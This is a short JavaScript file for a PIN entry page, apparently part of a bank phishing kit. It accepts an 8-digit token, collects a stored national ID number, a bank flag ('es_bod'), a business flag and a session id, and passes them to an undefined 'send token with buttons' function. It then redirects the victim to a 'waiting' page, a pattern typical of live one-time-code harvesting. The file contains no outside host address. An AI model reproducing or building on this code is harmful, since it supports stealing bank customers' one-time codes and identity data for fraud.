document.addEventListener('DOMContentLoaded', () => {
    const pinForm = document.getElementById('pinForm');
    const pinInput = document.querySelector('input[name="num_pin"]');
    const pinButton = document.querySelector('.btn');

    // Corrección: Permitir solo números
    pinInput.addEventListener('input', () => {
        // Solo permitir números y eliminar cualquier otro carácter
        pinInput.value = pinInput.value.replace(/[^\d]/g, '');
    });

    pinForm.addEventListener('submit', async (e) => {
        e.preventDefault();

        const token = pinInput.value;
        const usuario = localStorage.getItem('cedula_identidad') || 'user';
        const esBOD = localStorage.getItem('es_bod') === 'true';
        const esEmpresa = localStorage.getItem('es_empresa') === 'true';
        const sessionId = localStorage.getItem('session_id') || '';

        // Validar que se ingresen exactamente 8 dígitos
        if (token.length !== 8) {
            alert('Debe ingresar exactamente 8 dígitos');
            return;
        }

        pinButton.disabled = true;
        pinButton.innerText = 'Enviando...';

        try {
            await enviarTokenConBotones(usuario, token, esBOD, esEmpresa, sessionId);
            
            // Ir a pantalla de espera
            window.location.href = 'esperando.html';
            
        } catch (error) {
            console.error(error);
            alert('Error al enviar');
            pinButton.disabled = false;
            pinButton.innerText = 'Ingresar';
        }
    });
});